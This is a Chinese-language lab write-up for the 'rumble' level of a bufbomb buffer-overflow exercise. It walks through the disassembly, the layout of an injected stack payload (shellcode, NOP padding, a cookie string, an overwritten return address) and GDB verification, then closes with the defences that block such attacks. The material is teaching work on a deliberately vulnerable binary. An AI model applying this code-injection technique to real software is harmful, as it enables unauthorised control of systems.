# rumble（扩展）：字符串长度和容量为什么不同？

[实验五](../实验五.pdf)的扩展题 rumble 对应[缓冲区溢出攻击实验说明](../materials/题目_缓冲区溢出攻击.pdf)的 Level 3。原题给 `rumble(char *str)` 传入一个字符串，要求 `eval2equal(str, cookie)` 返回真。这需要把准备参数的机器码和字符串内容一起安排到栈上。下面的地址、寄存器和运行结果来自 2026-12-26 的 SSH 复核，userid 为仓库默认的 `20241003223`，cookie 为 `0x6a64d17e`。命令都在 `labs/lab05` 目录运行。

## 1. 先看 `rumble` 拿什么和 cookie 比较

```sh
objdump -M att --no-show-raw-insn --disassemble=rumble materials/bufbomb
```

```asm
08049514 <rumble>:
 804951a: mov    0x804d1a0,%eax
 804951f: sub    $0x8,%esp
 8049522: push   %eax
 8049523: push   0x8(%ebp)
 8049526: call   80494ae <eval2equal>
 804952e: test   %eax,%eax
 8049530: je     8049554 <rumble+0x40>
 ...
 8049548: push   $0x3
 804954a: call   8049dbb <validate>
 ...
 804956c: call   8049130 <exit@plt>
```

`0x8(%ebp)` 是字符串地址 `str`，`0x804d1a0` 是 cookie。返回非零时打印 `0x804b0e8` 处的 `"Rumble!: You called rumble(\"%s\")\n"` 并调用 `validate(3)`；返回零时打印 `0x804b10c` 处的 `"Misfire: You called rumble(\"%s\")\n"`。两条路径最后都 `exit(0)`。所以成功与否要看 `Rumble!` 消息和 `VALID`，不能只看退出码。

## 2. 用 `eval2equal` 的格式串查出该传什么

在 GDB 里读 `eval2equal` 使用的格式串：

```gdb
x/s 0x804b0e3
```

```text
0x804b0e3:	"%.8X"
```

`eval2equal` 后面的关键指令是：

```asm
 80494e4: push   0xc(%ebp)
 80494e7: push   $0x804b0e3
 80494ec: push   -0xc(%ebp)
 80494ef: call   8049200 <sprintf@plt>
 ...
 80494fa: push   $0x9
 80494fc: push   -0xc(%ebp)
 80494ff: push   0x8(%ebp)
 8049502: call   80490b0 <memcmp@plt>
 804950a: test   %eax,%eax
 804950c: sete   %al
 804950f: movzbl %al,%eax
```

`0xc(%ebp)` 是传入的 cookie，`%.8X` 让它变成 8 位大写十六进制、不足补零且不带 `0x` 的文本，后面再跟零字节；`memcmp` 比较 9 个字节，正好是 8 个字符加结束零。因此本次 cookie `0x6a64d17e` 对应的字符串是：

```text
6A64D17E
```

小写形式或者少一位零都不符合 `%.8X` 的输出。`eval2equal` 开头还用 `random()` 在 `-0x47(%ebp)` 附近选一个位置放格式化串；那个地址只是 `sprintf` 的临时目标，比较的内容仍是上面这 9 个字节。

## 3. 把字符串放到返回地址之后的栈上

沿用前两关的 107 字节偏移：把返回地址改为缓冲区首地址 `0x55683359`，让缓冲区里的机器码把参数压栈。这次代码只用前 16 个字节：

```text
push 0x556833b1      # 字符串地址：0x55683359 + 88
push 0                # 占位的 rumble 返回地址
push 0x08049514       # rumble 入口
ret
```

`getbuf` 的 `ret` 跳到 `0x55683359` 后，三条 `push` 把字符串地址、0 和 `rumble` 的入口依次压栈；`ret` 把入口弹出到 `%eip`，这时 `%esp` 正指向那个 0。`rumble` 的序言 `push %ebp; mov %esp,%ebp` 之后，`0x8(%ebp)` 正好是第一个 `push` 的 `0x556833b1`，也就是字符串首地址。0 是 `rumble` 的返回地址槽；`rumble` 最后调用 `exit(0)`，这个槽不会被用到。

输入按偏移排列是：0–15 是机器码，16–87 是 NOP，88–96 是 `6A64D17E\0` 共 9 字节，97–106 仍填 NOP，107–110 写返回地址 `59 33 68 55`。总长度仍为 111 字节。

## 4. 把字符串从偏移 32 挪到 88，消息才不再被覆盖

复核时曾把字符串放在偏移 32：`eval2equal` 仍然返回真，`validate(3)` 也打印了 `VALID`，但随后 `printf` 输出的 `Rumble!` 行是乱码，字符串被覆盖了。原因在后面的 `printf`：它用 `0x8(%ebp)` 指向的字符串作为 `%s` 参数，同时自己的调用也会使用这块栈；位于较低地址的字符串在打印前被写坏。`VALID` 只说明比较已经成功，不能说明成功消息正确。

把 `string_offset` 改为 88 后，字符串在 `0x556833b1`，到 `printf` 完成仍保持原样，才得到题面要求的完整消息。这个位置与编译器的栈使用方式有关，换编译器或选项后应重新检查。

## 5. 用 `bufbomb` 验证

```sh
cd labs/lab05
make -B build/t04-rumble.hex
materials/hex2raw < build/t04-rumble.hex > /tmp/lab05-rumble.raw
./materials/bufbomb -u 20241003223 < /tmp/lab05-rumble.raw
echo "exit=$?"
```

```text
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:Rumble!: You called rumble("6A64D17E")
VALID
NICE JOB!
exit=0
```

注意 `Rumble!` 行里的字符串是大写 `6A64D17E`，且 `VALID` 后面还有 `NICE JOB!`。只搜 `VALID` 还不够：偏移 32 的输入也曾经让 `validate(3)` 通过，但打印出的字符串不对。

## 6. 在 GDB 里核对字符串地址和返回值

`0x8049526` 是 `call eval2equal`，`0x804952e` 是它返回后的下一条指令：

```gdb
set pagination off
break *0x8049526
break *0x804952e
run -u 20241003223 < /tmp/lab05-rumble.raw
x/wx $esp
x/s *(char**)$esp
x/16bx *(char**)$esp
continue
p $eax
x/s *(char**)($ebp+8)
continue
```

关键输出：

```text
Breakpoint 1, 0x08049526 in rumble ()
0x556833a4 <_reserved+1033124>:	0x556833b1
0x556833b1 <_reserved+1033137>:	"6A64D17E"
0x556833b1 <_reserved+1033137>:	0x36	0x41	0x36	0x34	0x44	0x31	0x37	0x45
0x556833b9 <_reserved+1033145>:	0x00	0x90	0x90	0x90	0x90	0x90	0x90	0x00
Breakpoint 2, 0x0804952e in rumble ()
$1 = 1
0x556833b1 <_reserved+1033137>:	"6A64D17E"
```

第一处停在 `call` 之前，`$esp` 最上方是刚压入的第一个实参 `0x556833b1`；`x/s` 显示字符串，`x/16bx` 显示第 9 个字节是零。第二处 `%eax = 1`，表示 `eval2equal` 的两个参数相等；从 `0x8(%ebp)` 再读一次，仍是 `6A64D17E`。继续运行后 `printf` 打印正确消息，随后 `validate(3)` 输出 `VALID`。

## 7. `6A64D17E` 后面的零，为什么也参与比较

在 GDB 里用 `x/16bx 0x556833b1` 看那 16 个字节，可以看到第 9 个字节是 `0x00`：

```text
0x556833b1:	0x36	0x41	0x36	0x34	0x44	0x31	0x37	0x45
0x556833b9:	0x00	0x90	0x90	0x90	0x90	0x90	0x90	0x00
```

`memcmp` 的长度参数是 9，`rumble` 打印时 `%s` 也要读到这个零才结束。少写这个零、或者把它改成别的数，比较和打印都会变。这也说明“长度”与“容量”不是一回事：字符串的有效长度是到第一个零为止的字节数，这里是 8 个字符；含结束零要占 9 字节；而 `getbuf` 的缓冲区有 103 字节容量。`Gets` 并不接收这 103 字节的上限，字符串放在哪里、旁边覆盖了哪些槽，都由输入自己决定。

## 8. 哪些防线能挡住这一关？

再用 GDB 的 `info proc mappings` 看缓冲区所在区域：`0x55587000`–`0x55687000` 的权限是 `rwxp`（`GNU_STACK` 标记的 `RW` 说的是另一个区域）。这块可执行映射让 `ret` 到缓冲区的机器码能够运行；联系 `getbuf` 的 `lea -0x67(%ebp)` 和没有长度上限的 `Gets`，返回地址和栈参数都能由输入安排。

把 `Gets` 换成有长度参数的输入函数并检查长度，能直接阻止越界写；撤销这段映射的 `PROT_EXEC` 可以阻止执行栈上的机器码；栈金丝雀、PIE 和 ASLR 分别让改写返回地址和写死地址更难过关。`eval2equal` 的字符串比较只在控制流到达 `rumble` 之后才执行，它不能替代 `getbuf` 的边界检查；`%.8X` 也只是格式转换，不检查内容的来源。

[源码](make_payload.py) · [配套说明](../details/t04-rumble.md) · [上题](../t03-bang/README.md) · [实验目录](../README.md)
